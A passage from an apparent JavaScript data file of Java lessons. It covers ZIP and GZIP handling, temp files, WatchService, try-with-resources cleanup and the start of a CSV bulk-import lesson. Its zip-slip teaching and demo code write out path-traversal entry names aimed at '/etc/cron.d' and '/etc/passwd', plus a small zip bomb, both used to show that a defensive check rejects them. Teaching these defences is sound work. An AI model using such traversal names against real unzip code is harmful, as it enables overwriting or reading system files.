  cheat: ['0 ≤ position ≤ limit ≤ capacity; remaining() = limit − position.', 'fill → flip → drain → clear (all consumed) or compact (leftovers).', 'ch.read → n, -1 at the end, 0 if the buffer is full; while (buf.hasRemaining()) ch.write(buf).', 'Positional read/write(buf, pos) leaves the channel position alone.', 'Heap buffer = byte[] + extra copy; direct = native memory, reuse, MaxDirectMemorySize.', 'Default BIG_ENDIAN; views (slice, duplicate) share memory and reset the order.', 'map: page faults, page cache, 2 GB per MappedByteBuffer; Arena overload since 22.', 'transferTo = zero-copy (sendfile), not with TLS; force() = fsync.'],
}),
'watch-zip-temp': lesson({
  min: 22,
  learn: ['Compress data with GZIP and build and read ZIP archives entry by entry', 'Defend an unzip routine against zip slip and zip bombs', 'Create temporary files and directories safely, and delete them reliably', 'React to new files with `WatchService`, including its gaps: overflow, `reset`, half-written files', 'Explain the order of closing and suppressed exceptions in try-with-resources', 'Choose a cleanup mechanism: try-with-resources, `Cleaner`, shutdown hook, `deleteOnExit`'],
  met: ['Entries', 'Safe', 'Cleanup'],
  boxes: [['zip', 'Archives', 'folder', 'gzip · zip · jar'], ['temp', 'Temp files', 'clock', 'createTempFile'], ['watch', 'WatchService', 'eye', 'directory events'], ['close', 'Cleanup', 'shield', 'try-with-resources']],
  extra: { mem: { k: 'chips', x: 500, y: 320, w: 860, l: 'INSIDE A ZIP FILE', c: ['PK  report.csv       header + compressed data', 'PK  docs/readme.txt  header + compressed data', 'central directory: names, sizes, offsets (written last)'] } },
  steps: [
    { tag: 'SETUP', n: 'The question', h: 'The small file jobs behind every real system',
      p: ['Applications constantly do file chores: unpack an uploaded archive, compress an export, create a scratch file for a report, pick up orders that a partner drops into a folder. Each one is a few lines with the JDK, and each has a well-known way of going wrong: an archive that writes outside its folder, a disk filled with forgotten temp files, or an order read while it was still being written.',
        'This lesson covers the tools together, because they appear together: `java.util.zip` for compression, `Files.createTempFile` for scratch space, `WatchService` for directory events, and try-with-resources to make sure that everything is released. The security parts come up in interviews and code reviews, so pay attention to the two attacks on unzip code.'],
      c: ['key', 'Each of these tasks is short to write and has one classic failure. Learn the failure with the API.'], on: ['zip', 'temp', 'watch', 'close'], o: { mem: { hl: [0, 1] } }, note: 'upload.zip → temp dir → validate → process → delete, whatever happens in between', m: ['-', '-', '-'] },
    { tag: 'CONCEPT', n: 'GZIP', h: 'GZIP compresses one stream of bytes',
      p: ['`GZIPOutputStream` and `GZIPInputStream` are decorators: wrap any stream, and bytes are compressed or decompressed on the way. The format holds **one** piece of data without a directory of files; that is why Linux combines it with tar. The algorithm is DEFLATE: repeated sequences become references to earlier text, so logs, JSON and CSV often shrink to between a tenth and a third, while JPEG or already compressed data does not shrink at all.',
        'The trailer with a checksum and the length is written on **close** (or `finish()`). Reading a file whose writer was not closed fails with `EOFException: Unexpected end of ZLIB input stream`, a message that nearly always means “close the output before reading it”. HTTP uses the same format for `Content-Encoding: gzip`, but Java’s `HttpClient` does not decompress responses for you.'],
      c: ['warn', '“Unexpected end of ZLIB input stream” usually means the GZIPOutputStream was not closed before its bytes were used.'], on: ['zip', 'close'], o: { mem: { c: ['status=ok;status=ok;status=ok;…   10,000 bytes', '→ DEFLATE: “repeat the last 10 bytes”', '→ fewer than 200 bytes'], hl: [2] } }, note: 'try (var out = new GZIPOutputStream(sink)) { out.write(text); }   // close writes the trailer', m: ['1', 'yes', 'close'] },
    { tag: 'CONCEPT', n: 'ZIP', h: 'ZIP holds many named entries and a directory at the end',
      p: ['To write: `putNextEntry(new ZipEntry("docs/readme.txt"))`, write the bytes, `closeEntry()`, repeat. Names use **forward slashes** on every platform, and a name ending in `/` is a directory. Each entry is compressed separately, so a single file can be read without unpacking the rest. `close()` writes the **central directory**, the list of names, sizes and offsets.',
        'There are two ways to read. `ZipInputStream` goes through entries in order and works on any stream, such as an upload. `ZipFile` needs a real file and uses the central directory for direct access by name, which makes it faster for picking out one entry. A third option treats the archive as a `FileSystem`. JAR, DOCX, XLSX and EPUB files are all ZIP archives, so the same code opens them.'],
      c: ['key', 'ZipInputStream: sequential, any source. ZipFile: random access, needs a file.'], on: ['zip'], o: { mem: { hl: [0, 1, 2] } }, note: 'for (ZipEntry e; (e = in.getNextEntry()) != null; ) { … in.readAllBytes() ends at the entry … }', m: ['many', '-', 'close'] },
    { tag: 'PROBLEM', n: 'Zip slip', h: 'Attack 1: an entry named `../../etc/evil.sh`',
      p: ['Entry names are just text chosen by whoever made the archive. Code that writes to `target.resolve(entry.getName())` without a check lets `../../etc/cron.d/job` escape from the folder and overwrite any file the process may write. The vulnerability is called **zip slip**; in 2018 it was found in thousands of projects and many libraries, across several languages.',
        'The defence is the path traversal check from the last lesson: resolve, normalise, then verify `startsWith(root)` and reject the archive if it fails. Use `Path`, not `String`, comparison. Also decide what to do with absolute names, duplicates and names that differ only in case, which collide on Windows and macOS. Reject the whole archive instead of skipping the bad entry, since an archive with such a name is not an accident.'],
      c: ['warn', 'Never build an output path from an entry name without normalize() and startsWith(root).'], bad: ['zip'], on: ['close'], o: { mem: { c: ['root  = /srv/uploads/42', 'entry = ../../../etc/cron.d/job', 'root.resolve(entry).normalize() → /etc/cron.d/job → reject'], hl: [2] } }, note: 'Path p = root.resolve(entry.getName()).normalize(); if (!p.startsWith(root)) throw new IOException(…);', m: ['many', 'checked', '-'] },
    { tag: 'PROBLEM', n: 'Zip bomb', h: 'Attack 2: 42 kilobytes that unpack to petabytes',
      p: ['DEFLATE can compress repetitive data about 1,000 to 1, and archives can contain archives. A famous 42 KB file expands to 4.5 petabytes when fully unpacked. A service that unpacks uploads without limits runs out of disk or memory from one small request. The entry’s `getSize()` is no protection: the attacker wrote that number, and it may be -1 or false.',
        'So **count the bytes you actually read** and stop at a limit: total size, size per entry, number of entries and, if you unpack nested archives, depth. The demo reads at most the remaining budget plus one byte, which detects the excess without ever holding it in memory. Do the work in a temp directory with limited space, so that an aborted unpack leaves nothing behind.'],
      c: ['key', 'Limit what comes out of the decompressor, not what the header claims.'], bad: ['zip'], o: { mem: { c: ['budget: total ≤ 1,000 bytes', 'big.txt: compressed ~120 bytes → 100,000 bytes', 'after 1,001 bytes: stop with IOException'], hl: [2] } }, note: 'byte[] data = in.readNBytes((int) (maxTotal - total) + 1);   if ((total += data.length) > maxTotal) throw …', m: ['many', 'limited', 'abort'], hub: [['fast', 'file-uploads']] },
    { tag: 'CONCEPT', n: 'Temp files', h: 'Temporary files: let the JDK choose the name',
      p: ['`Files.createTempFile("report-", ".csv")` creates a new, empty file with an unpredictable name in the directory given by `java.io.tmpdir`, and on Linux and macOS with permissions for the owner only. Building a name yourself, for example from the time, is unsafe: two requests can collide, and on a shared machine an attacker could create the file or a symbolic link first. `createTempDirectory` does the same for folders.',
        'The JDK **never deletes** them for you. Delete in a `finally` block or after the try-with-resources that used them. `StandardOpenOption.DELETE_ON_CLOSE` removes the file when its stream closes. If you want to publish the result with an atomic move, create the temp file in the **target’s** directory: `/tmp` is often another file system, and a move between file systems is not atomic.'],
      c: ['tip', 'For write-then-rename, use createTempFile(targetDir, …) so that both names are on the same file system.'], on: ['temp', 'close'], o: { mem: { c: ['createTempFile("report-", ".csv") → /tmp/report-8327….csv (rw-------)', 'try { … } finally { Files.deleteIfExists(tmp); }', 'DELETE_ON_CLOSE: removed with the stream'], hl: [0, 1] } }, note: 'Path tmp = Files.createTempFile(target.getParent(), "export-", ".tmp");', m: ['1', 'yes', 'yours'] },
    { tag: 'PROBLEM', n: 'deleteOnExit', h: 'Why `deleteOnExit` fills the disk and the heap',
      p: ['`file.deleteOnExit()` sounds ideal, but it runs only at a **normal** shutdown of the JVM. A server runs for weeks, so its temp files pile up for weeks; after `kill -9`, a crash or an out-of-memory kill they stay for good. In addition, each call stores the path in a static set that is never reduced, so a service that calls it on every request has a slow **memory leak**.',
        'It is fine in a short command-line tool. In a service, delete right after use, and add a **janitor** as a second line: at startup, or on a schedule, remove files with your own prefix that are older than, say, a day. In containers, put temp data on a volume with a size limit, so that a leak ends in a clear “no space left” error for one pod and does not take the whole node down.'],
      c: ['warn', 'deleteOnExit in a long-running service leaks disk space and heap at the same time.'], bad: ['temp'], on: ['close'], o: { mem: { c: ['request 1 … 1,000,000 → deleteOnExit()', 'disk: 1,000,000 files   heap: 1,000,000 paths', 'kill -9 → none of them deleted'], hl: [1, 2] } }, note: 'finally { Files.deleteIfExists(tmp); }   +   cleanup of old files at startup', m: ['n', 'no', 'too late'] },
    { tag: 'CONCEPT', n: 'WatchService', h: '`WatchService`: events when a directory changes',
      p: ['Register a directory for `ENTRY_CREATE`, `ENTRY_MODIFY` or `ENTRY_DELETE`, then call `take()` (wait) or `poll(timeout)`. You receive a `WatchKey` with a list of events; `event.context()` is the **file name only**, so resolve it against the directory. After processing call **`key.reset()`**: without it you never get another event for that directory, the most common mistake with this API.',
        'On Linux it uses inotify and on Windows native notifications, so events arrive in milliseconds; on macOS the JDK polls every few seconds. It watches **one directory**, not its subfolders, so a tree needs one registration per folder. Network shares often deliver no events at all, because the change happened on another machine: there you must poll.'],
      c: ['warn', 'No key.reset() means no further events, and no error either.'], on: ['watch'], o: { mem: { c: ['dir.register(ws, ENTRY_CREATE)', 'key = ws.take() → pollEvents() → dir.resolve(context)', 'key.reset()   ← forget this and the watcher goes silent'], hl: [2] } }, note: 'ENTRY_CREATE order-1.csv -> A1,3', m: ['events', '-', 'reset()'], v: 'Java 7' },
    { tag: 'CASE', n: 'Half a file', h: 'Case: the importer reads orders that are not finished',
      p: ['A partner copies a 200 MB file into the inbox. `ENTRY_CREATE` fires as soon as the name **appears**, when the file is still empty or half complete. The importer opens it at once, reads a truncated file, and loses orders. Waiting a second, or until the size stops changing, only makes the bug rarer, since a slow network can pause for longer.',
        'The reliable solution is a **protocol**: the sender writes `order-1.csv.tmp` and renames it when finished, and the receiver ignores everything except `.csv`. If you cannot change the sender, ask for a marker file (`order-1.done`) or a checksum file. The receiver then moves the file to `processing/` before reading, so a second instance cannot take the same one, and finally to `done/` or `failed/`.'],
      c: ['key', 'CREATE means “a name appeared”, not “the content is complete”. Agree on rename-when-done.'], bad: ['watch'], on: ['temp'], o: { mem: { c: ['inbox/order-1.csv.tmp   ignored', 'rename → inbox/order-1.csv   event', 'move → processing/ → done/ or failed/'], hl: [1, 2] } }, note: 'Files.move(tmp, dir.resolve("order-1.csv"), ATOMIC_MOVE);', m: ['1', 'after rename', 'done/'] },
    { tag: 'PROBLEM', n: 'Missed events', h: 'Events are hints: overflow, duplicates and restarts',
      p: ['The operating system’s event queue is limited. When too many changes arrive at once, some are dropped, and you get an **`OVERFLOW`** event that means “something happened, I no longer know what”. One save in an editor can also produce several `MODIFY` events, or a delete and a create. And files that arrived while your program was **not running** produce no event at all.',
        'A dependable importer therefore treats an event as a wake-up signal only: on every event, on overflow, at startup and every few minutes, it **scans the directory** and handles whatever is there. Processing must be idempotent, so that seeing a file twice is harmless. With this design the watcher only improves speed; correctness comes from the scan.'],
      c: ['key', 'Correctness from scanning, speed from watching.'], bad: ['watch'], on: ['close'], o: { mem: { c: ['startup        → scan', 'event          → scan', 'OVERFLOW       → scan', 'every 5 min    → scan'], hl: [0, 2] } }, note: 'if (ev.kind() == StandardWatchEventKinds.OVERFLOW) { rescan(); continue; }', m: ['maybe lost', 'scan', '-'] },
    { tag: 'THEORY', n: 'Closing order', h: 'try-with-resources: reverse order and suppressed exceptions',
      p: ['Resources close in **reverse order** of opening, before any `catch` or `finally` of the same statement runs. If the body throws and `close()` throws as well, the body’s exception wins, and the others are attached to it as **suppressed** exceptions, shown in the stack trace and available through `getSuppressed()`. In old code with `finally { in.close(); }`, the exception from `close` replaced the real one and hid the cause.',
        'The demo opens A and B, fails in the body and in both close methods, and still reports “work failed” with the two others suppressed. A resource that is `null` is simply skipped. `AutoCloseable.close()` may throw any exception, `Closeable.close()` only `IOException`, and `Closeable` must also tolerate being called twice. Make your own `close()` idempotent and avoid throwing from it.'],
      c: ['key', 'Body exception wins, close exceptions are suppressed, resources close in reverse order.'], on: ['close'], o: { mem: { c: ['open A → open B → body throws', 'close B (throws) → close A (throws)', 'catch: work failed + suppressed [B, A]'], hl: [2] } }, note: 'work failed + suppressed [close B failed, close A failed]', m: ['2', 'yes', 'B, A'], v: 'Java 7' },
    { tag: 'TRADE-OFF', n: 'Cleanup options', h: 'Which cleanup mechanism for which lifetime?',
      p: ['If a resource belongs to one **block**, use try-with-resources. If it belongs to an **object**, such as a connection pool, implement `AutoCloseable` and let the owner close it; Spring calls `close()` on its beans at shutdown. If it belongs to the **process**, use a shutdown hook (`Runtime.getRuntime().addShutdownHook`), which runs on normal exit and on SIGTERM, but not on `kill -9`, and which must finish quickly.',
        '`Cleaner` (Java 9) runs an action some time after an object has become unreachable. It is a **safety net** for forgotten closes, not a plan, because nobody knows when the GC will run. It replaces `finalize()`, which is deprecated for removal. The cleaning action must not refer to the object itself, otherwise the object never becomes unreachable and the action never runs.'],
      c: ['tip', 'Block → try-with-resources. Object → AutoCloseable with a clear owner. Process → shutdown hook. Cleaner only as a net.'], on: ['close'], o: { mem: { c: ['block    try-with-resources     certain, immediate', 'object   AutoCloseable + owner  certain, at shutdown', 'process  shutdown hook          not on kill -9', 'net      Cleaner                some time, maybe never'], hl: [0, 1] } }, note: 'docker stop → SIGTERM → shutdown hooks → after 10 s SIGKILL', m: ['-', '-', 'by lifetime'] },
    { tag: 'RECAP', n: 'Rule table', h: 'Archives, temp files, watching and cleanup in one table',
      p: ['GZIP compresses one stream and ZIP holds many entries; both need `close()` to be complete. Unpacking foreign archives requires a path check against zip slip and a byte budget against zip bombs. Temp files come from `createTempFile`, are deleted by you, and live next to the target when you plan an atomic rename.',
        '`WatchService` tells you that something changed, not that a file is complete or that you have seen everything, so combine it with renames and regular scans. try-with-resources closes in reverse order and keeps the real exception. The last lesson of the module puts all of this to work in a CSV import and export that handles files larger than memory.'],
      c: ['key', 'Check names, count bytes, delete your temp files, scan as well as watch.'], on: ['zip', 'temp', 'watch', 'close'], o: { mem: { hl: [0, 1, 2] } }, note: 'GZIP · ZipInputStream · createTempFile · ATOMIC_MOVE · reset() · getSuppressed()', m: ['-', 'yes', 'yes'],
      table: [['Task', 'Tool', 'Classic failure'], ['Compress one stream', 'GZIPOutputStream', 'not closed: truncated'], ['Read an uploaded zip', 'ZipInputStream', 'zip slip, zip bomb'], ['One entry from a zip file', 'ZipFile', 'forgetting to close it'], ['Scratch file', 'Files.createTempFile', 'never deleted'], ['Publish a file', 'temp in the same dir + ATOMIC_MOVE', 'temp on another file system'], ['React to new files', 'WatchService + scan', 'missing reset(), half files, OVERFLOW'], ['Release resources', 'try-with-resources', 'exception hidden by close()'], ['Last resort', 'Cleaner', 'treating it as the plan']] },
  ],
  code: { title: 'JAVA', name: 'Main.java', noviz: true, src: `import java.io.*;
import java.nio.charset.StandardCharsets;
import java.util.*;
import java.util.zip.*;

public class Main {
    static byte[] zip(Map<String, String> files) throws IOException {
        ByteArrayOutputStream bytes = new ByteArrayOutputStream();
        try (ZipOutputStream out = new ZipOutputStream(bytes)) {
            for (Map.Entry<String, String> f : files.entrySet()) {
                out.putNextEntry(new ZipEntry(f.getKey()));
                out.write(f.getValue().getBytes(StandardCharsets.UTF_8));
                out.closeEntry();
            }
        }                                                  // close() writes the central directory
        return bytes.toByteArray();
    }

    static void unzip(byte[] archive, long maxTotal) throws IOException {
        long total = 0;
        try (ZipInputStream in = new ZipInputStream(new ByteArrayInputStream(archive))) {
            for (ZipEntry e; (e = in.getNextEntry()) != null; ) {
                String name = e.getName();
                if (name.startsWith("/") || name.contains("..")) {   // zip slip: see the files tab for the Path check
                    System.out.println("  rejected " + name);
                    continue;
                }
                byte[] data = in.readNBytes((int) (maxTotal - total) + 1);
                total += data.length;
                if (total > maxTotal) throw new IOException("archive expands beyond " + maxTotal + " bytes");
                System.out.println("  " + name + " " + data.length + " bytes");
            }
        }
    }

    static class Res implements AutoCloseable {
        final String name;
        Res(String name) { this.name = name; System.out.println("open " + name); }
        void use() { throw new IllegalStateException("work failed"); }
        @Override public void close() { System.out.println("close " + name); throw new IllegalArgumentException("close " + name + " failed"); }
    }

    public static void main(String[] args) throws IOException {
        // GZIP: one compressed stream, no file names
        byte[] text = "status=ok;".repeat(1000).getBytes(StandardCharsets.UTF_8);
        ByteArrayOutputStream gz = new ByteArrayOutputStream();
        try (GZIPOutputStream out = new GZIPOutputStream(gz)) { out.write(text); }
        byte[] back;
        try (GZIPInputStream in = new GZIPInputStream(new ByteArrayInputStream(gz.toByteArray()))) { back = in.readAllBytes(); }
        System.out.println(text.length + " bytes, gzip smaller than 200: " + (gz.size() < 200) + ", equal after: " + Arrays.equals(text, back));

        // ZIP: many named entries
        Map<String, String> files = new LinkedHashMap<>();
        files.put("report.csv", "id,qty\\nA1,3\\n");
        files.put("../../etc/evil.sh", "rm");
        files.put("docs/readme.txt", "hello");
        byte[] archive = zip(files);
        System.out.println("magic " + (char) archive[0] + (char) archive[1]);
        unzip(archive, 1_000);

        byte[] bomb = zip(Map.of("big.txt", "0".repeat(100_000)));
        try {
            unzip(bomb, 1_000);
        } catch (IOException e) {
            System.out.println(e.getMessage());
        }
        CRC32 crc = new CRC32();
        crc.update("123456789".getBytes(StandardCharsets.US_ASCII));
        System.out.println(Long.toHexString(crc.getValue()));

        // try-with-resources: reverse order, suppressed exceptions
        try (Res a = new Res("A"); Res b = new Res("B")) {
            b.use();
        } catch (IllegalStateException e) {
            System.out.println(e.getMessage() + " + suppressed " + Arrays.stream(e.getSuppressed()).map(Throwable::getMessage).toList());
        }
    }
}`, out: `10000 bytes, gzip smaller than 200: true, equal after: true
magic PK
  report.csv 12 bytes
  rejected ../../etc/evil.sh
  docs/readme.txt 5 bytes
archive expands beyond 1000 bytes
cbf43926
open A
open B
close B
close A
work failed + suppressed [close B failed, close A failed]` },
  codes: [
    { title: 'JAVA', name: 'Inbox.java', local: 'watches a real directory', note: 'Publish with an atomic rename, receive the event, read the complete file, clean everything up. On macOS the event can take several seconds, because the JDK polls there.', src: `import java.io.IOException;
import java.nio.file.*;
import java.util.*;
import java.util.concurrent.TimeUnit;
import java.util.stream.Stream;

public class Main {
    static Path safeResolve(Path target, String entry) throws IOException {
        Path root = target.toAbsolutePath().normalize();
        Path p = root.resolve(entry).normalize();
        if (!p.startsWith(root)) throw new IOException("entry outside target: " + entry);
        return p;
    }

    public static void main(String[] args) throws Exception {
        Path dir = Files.createTempDirectory("inbox");
        try (WatchService ws = dir.getFileSystem().newWatchService()) {
            dir.register(ws, StandardWatchEventKinds.ENTRY_CREATE);      // this directory only, not its children

            // publish atomically: write under a temporary name, then rename
            Path tmp = Files.createTempFile(dir, "order-", ".tmp");
            Files.writeString(tmp, "A1,3");
            Files.move(tmp, dir.resolve("order-1.csv"), StandardCopyOption.ATOMIC_MOVE);

            boolean seen = false;
            while (!seen) {
                WatchKey key = ws.poll(20, TimeUnit.SECONDS);
                if (key == null) break;
                for (WatchEvent<?> ev : key.pollEvents()) {
                    if (ev.kind() == StandardWatchEventKinds.OVERFLOW) continue;   // events lost: rescan
                    if (ev.context().toString().endsWith(".csv")) {
                        System.out.println(ev.kind() + " " + ev.context() + " -> " + Files.readString(dir.resolve((Path) ev.context())));
                        seen = true;
                    }
                }
                if (!key.reset()) break;                                  // directory is gone
            }

            System.out.println(dir.relativize(safeResolve(dir.toAbsolutePath(), "docs/../a.txt")));
            try {
                safeResolve(dir, "../../etc/passwd");
            } catch (IOException e) {
                System.out.println(e.getMessage());
            }
        } finally {
            try (Stream<Path> walk = Files.walk(dir)) {
                for (Path p : walk.sorted(Comparator.reverseOrder()).toList()) Files.delete(p);
            }
        }
        System.out.println("gone " + Files.notExists(dir));
    }
}`, out: `ENTRY_CREATE order-1.csv -> A1,3
a.txt
entry outside target: ../../etc/passwd
gone true` },
  ],
  quiz: [
    ['What is zip slip?', ['A corrupt archive', 'An entry name with ../ that escapes the target folder', 'A very large archive'], 1, 'Resolve, normalise and check startsWith(root) before writing.'],
    ['Your watcher reports one event and then stays silent. What is missing?', ['key.reset()', 'A second thread', 'ENTRY_MODIFY'], 0, 'A key that is not reset is never queued again.'],
    ['Resources A and B are opened in this order. In which order are they closed?', ['A, then B', 'B, then A', 'Unspecified'], 1, 'Reverse order, so that a wrapper closes before what it wraps.'],
  ],
  cheat: ['GZIP = one stream; ZIP = entries + central directory written on close; names use “/”.', 'ZipInputStream sequential, ZipFile random access, newFileSystem(zip) = Path API.', 'Zip slip: root.resolve(name).normalize().startsWith(root). Zip bomb: count output bytes, limit entries.', 'createTempFile: unique, private, yours to delete; DELETE_ON_CLOSE; same directory for ATOMIC_MOVE.', 'deleteOnExit leaks in servers.', 'WatchService: one directory, context() = name, key.reset(), OVERFLOW → rescan, CREATE ≠ complete.', 'try-with-resources: reverse order, body exception wins, getSuppressed().', 'Cleaner = net; shutdown hook = SIGTERM yes, kill -9 no.'],
}),
'file-import-export': lesson({
  min: 24,
  learn: ['Design an import that uses constant memory whatever the file size', 'Parse CSV by the rules of RFC 4180 and explain why `split(",")` fails', 'Validate row by row, collect errors with row numbers, and decide between all-or-nothing and partial import', 'Write in batches, make the import restartable and idempotent', 'Export safely: streaming, quoting, formula injection, BOM for Excel, atomic publish', 'Answer the interview question “import a 10 GB CSV into a database”'],
  met: ['Memory', 'Rows', 'DB trips'],
  boxes: [['read', 'Read', 'doc', 'stream, never load'], ['parse', 'Parse & validate', 'filter', 'RFC 4180 · errors by row'], ['batch', 'Batch', 'layers', '500–1000 rows'], ['sink', 'Database / export', 'db', 'upsert · quote · rename']],
  extra: { mem: { k: 'chips', x: 500, y: 320, w: 860, l: 'ORDERS.CSV', c: ['A1,"fast, please",19.90        comma inside quotes', 'A2,"say ""hi""",5.00           doubled quotes', 'A3,oops                        too few fields', 'A4,"two⏎lines",7.50            line break inside quotes', 'A5,=1+1,abc                    not a number'] } },
  steps: [
    { tag: 'SETUP', n: 'The question', h: '“Import a 10 GB CSV into the database. You have 512 MB of heap.”',
      p: ['This is a popular practical interview question, because it looks trivial and touches everything: memory, text encoding, parsing, validation, transactions, performance and restarts. The naive version, `Files.readAllLines`, then `split(",")`, then one `INSERT` per line, fails on each of these points. It also happens to be the version most people write first.',
        'The shape of a good answer is a **pipeline**: read a little, parse it, validate it, collect a batch, write the batch, forget it, repeat. At any moment memory holds one read buffer and one batch, so a 10 GB file needs no more heap than a 10 MB file. This lesson builds such a pipeline in plain Java and then discusses what production adds.'],
      c: ['key', 'Memory use should depend on the batch size, never on the file size.'], on: ['read', 'parse', 'batch', 'sink'], f: [['read', 'parse', 'good', ''], ['parse', 'batch', 'good', ''], ['batch', 'sink', 'good', '']], o: { mem: { hl: [0, 1, 3] } }, note: 'read → parse → validate → batch → write → forget → repeat', m: ['constant', '100 M', '100 K'] },
    { tag: 'PROBLEM', n: 'Why it dies', h: 'What `readAllLines` really costs',
      p: ['Ten gigabytes of text become far more than ten gigabytes of objects. Each line is a `String` (about 24 bytes) with its own `byte[]` (16 bytes plus the text, rounded up), and the list holds a reference to each. Short lines can double in size. The program fails with `OutOfMemoryError: Java heap space`, or it spends its time in garbage collection long before that.',
        '“Give it more memory” only moves the limit to the next larger file. The same trap hides in less obvious places: `stream.toList()` at the end of a lazy pipeline, `sorted()`, a `HashSet` of all keys used to find duplicates, or JPA’s persistence context, which keeps every saved entity until you call `flush()` and `clear()`. When you review an import, look for **anything that grows with the number of rows**.'],
      c: ['warn', 'Laziness ends at the first collector that keeps everything: toList, sorted, a set of all IDs, the JPA session.'], bad: ['read'], o: { mem: { c: ['"A1,x,1" = 6 bytes in the file', 'String 24 + byte[] 24 + reference 4 = about 52 bytes on the heap', '10 GB file → OutOfMemoryError'], hl: [1, 2] } }, note: 'List<String> all = Files.readAllLines(path);   // ✗ grows with the file', m: ['file × 2–8', 'all', '-'] },
    { tag: 'THEORY', n: 'CSV rules', h: 'CSV is a format with rules: RFC 4180',
      p: ['Fields are separated by commas, records by CRLF. A field that contains a comma, a quote or a line break must be enclosed in **double quotes**, and a quote inside it is written twice: `"say ""hi"""`. Line breaks inside quotes belong to the field, so one record can span several lines. Spaces are part of the data, and the header line is optional.',
        'Real files add variations: semicolons where the comma is the decimal separator (common in German or French Excel exports), tabs, only `\\n` as the line ending, a missing final newline, and a **byte order mark** at the start that glues `\\uFEFF` to your first column name. Nothing in the file announces which variation was used, so separator, encoding and header belong in an agreement with whoever sends it.'],
      c: ['key', 'Quotes protect commas, line breaks and (doubled) quotes. A record is not the same as a line.'], on: ['parse'], o: { mem: { hl: [0, 1, 3] } }, note: 'A2,"say ""hi""",5.00   →   [A2, say "hi", 5.00]', m: ['-', 'record ≠ line', '-'] },
    { tag: 'PROBLEM', n: 'split(",")', h: 'Why `line.split(",")` is the wrong parser',
      p: ['`split(",")` breaks on three levels. It cuts quoted commas: `A1,"fast, please",19.90` gives four parts. It sees only one line, so `readLine()` has already torn a field with a line break in two. And it has a trap of its own: **trailing empty strings are dropped**, so `"a,b,,".split(",")` has length 2 and an `ArrayIndexOutOfBoundsException` waits for the first row with empty last columns. `split(",", -1)` keeps them.',
        'It can be acceptable for a format that **you** generate and that is guaranteed to contain neither quotes nor commas in the data. For anything from outside, use a library: Apache Commons CSV, OpenCSV, FastCSV, Univocity or Jackson’s CSV module. In an interview, name one and then offer to sketch the state machine, which is exactly the next step.'],
      c: ['warn', '"a,b,,".split(",") has 2 elements, not 4. Use split(",", -1) if you must split at all.'], bad: ['parse'], o: { mem: { c: ['A1,"fast, please",19.90 → [A1], ["fast], [ please"], [19.90]', '"a,b,,".split(",")     → [a, b]', '"a,b,,".split(",", -1) → [a, b, , ]'], hl: [0, 1] } }, note: 'CSVFormat.RFC4180.parse(reader)   // Apache Commons CSV: lazy, correct', m: ['-', 'wrong', '-'] },
    { tag: 'SOLUTION', n: 'State machine', h: 'The parser: one character at a time, one flag',
      p: ['A correct parser needs a single state: **inside quotes or not**. Outside, a comma ends the field, a line feed ends the record, and a quote switches to “inside”. Inside, every character is data except a quote. After a quote, look at the next character: another quote means one literal quote, anything else means the quoted part is over. `PushbackReader` lets you put that next character back.',
        'The parser hands each finished record to a `Consumer<List<String>>` and starts a new one, so it stores one record only. Two end-of-file cases need care: a last line **without** a newline must still be delivered, and a file that ends **inside quotes** is damaged and should be reported. Without that check, one missing quote silently swallows the rest of the file into one giant field.'],
      c: ['key', 'One boolean (quoted) plus one character of lookahead is enough for complete RFC 4180 parsing.'], on: ['read', 'parse'], f: [['read', 'parse', 'good', 'char']], o: { mem: { c: ['outside:  ,  → end of field      \\n → end of record      " → inside', 'inside:   "" → one quote         " → outside            else → data', 'end of file while inside → error'], hl: [0, 1, 2] } }, note: 'static void parse(Reader source, Consumer<List<String>> row)', m: ['1 record', 'streamed', '-'] },
    { tag: 'CONCEPT', n: 'Validation', h: 'Bad rows: report them all, with their row numbers',
      p: ['An import that stops at the first bad row is painful for users: they fix row 4, upload again, and learn about row 6. Validate each row, **collect** the errors with row number, column and reason, and continue. Limit the list, for example to 1,000 errors, since a file in the wrong format would otherwise produce millions. Turn strings into typed records early, so later code handles `Order` and not `List<String>`.',
        'Then decide on the policy with the business side. **All or nothing** suits payments: validate the complete file first, and import only if there are no errors. **Partial import** suits product catalogues: valid rows go in, and the rejected ones are offered as a download with a reason column. Parse amounts with `BigDecimal` and dates with a fixed `DateTimeFormatter`; never depend on the server’s default locale.'],
      c: ['tip', 'Give rejected rows back as a file with an extra “reason” column: users can fix and re-upload just those.'], on: ['parse'], o: { mem: { c: ['row 4: expected 3 fields, got 2', 'row 6: bad amount abc', 'saved 4, rejected 2'], hl: [0, 1] } }, note: 'errors [row 4: expected 3 fields, got 2, row 6: bad amount abc]', m: ['errors ≤ 1000', 'checked', '-'] },
    { tag: 'CONCEPT', n: 'Batching', h: 'Batches: 1,000 rows per round trip instead of one',
      p: ['A single `INSERT` over the network takes perhaps 1 ms, nearly all of it waiting. For 100 million rows that is **28 hours**. Sending 1,000 rows in one JDBC batch costs a few milliseconds per trip, so the same work takes minutes. Use `PreparedStatement.addBatch()` and `executeBatch()`, switch auto-commit off, and commit once per batch. For PostgreSQL add `reWriteBatchedInserts=true`, and for MySQL `rewriteBatchedStatements=true`.',
        'Beyond 500 to 5,000 rows the gain flattens, while locks, undo data and the cost of a failure grow. The classic bug is the **last batch**: rows are written when the list reaches 1,000, the loop ends with 437 left over, and they disappear. Always flush after the loop, as the demo does. For really large loads, the database’s own bulk loader (`COPY`, `LOAD DATA`) is several times faster again.'],
      c: ['warn', 'Flush the last, partly filled batch after the loop: a multiple-of-1000 test file will not reveal the bug.'], on: ['batch', 'sink'], f: [['batch', 'sink', 'good', 'executeBatch']], o: { mem: { c: ['batch of 2 [A1, A2] → one round trip', 'batch of 2 [A4, A6] → flush after the loop', '100 M rows: 1 by 1 = 28 h · in 1,000s = minutes'], hl: [1, 2] } }, note: 'if (batch.size() == 1000) flush.run();   …   flush.run();   // after the loop', m: ['1 batch', '1000', 'rows / 1000'], hub: [['rest', 'bulk-operations']] },
    { tag: 'THEORY', n: 'Restart', h: 'The import crashed at row 60 million. Now what?',
      p: ['One transaction around the whole file would be clean, but it runs for hours, blocks other work and rolls everything back on failure. With a commit per batch, a crash leaves half the file imported, so running it again must not create duplicates. Make writing **idempotent**: a unique business key and an upsert (`INSERT … ON CONFLICT DO UPDATE`), so importing a row twice has the same result as once.',
        'Add a **checkpoint**: store the number of processed records in the same transaction as the batch, and on restart skip that many. Another widely used design loads everything into a **staging table** first and then moves it into the real table with one SQL statement, which brings back all-or-nothing and lets SQL do the duplicate check. Spring Batch provides chunks, checkpoints and skip rules ready-made.'],
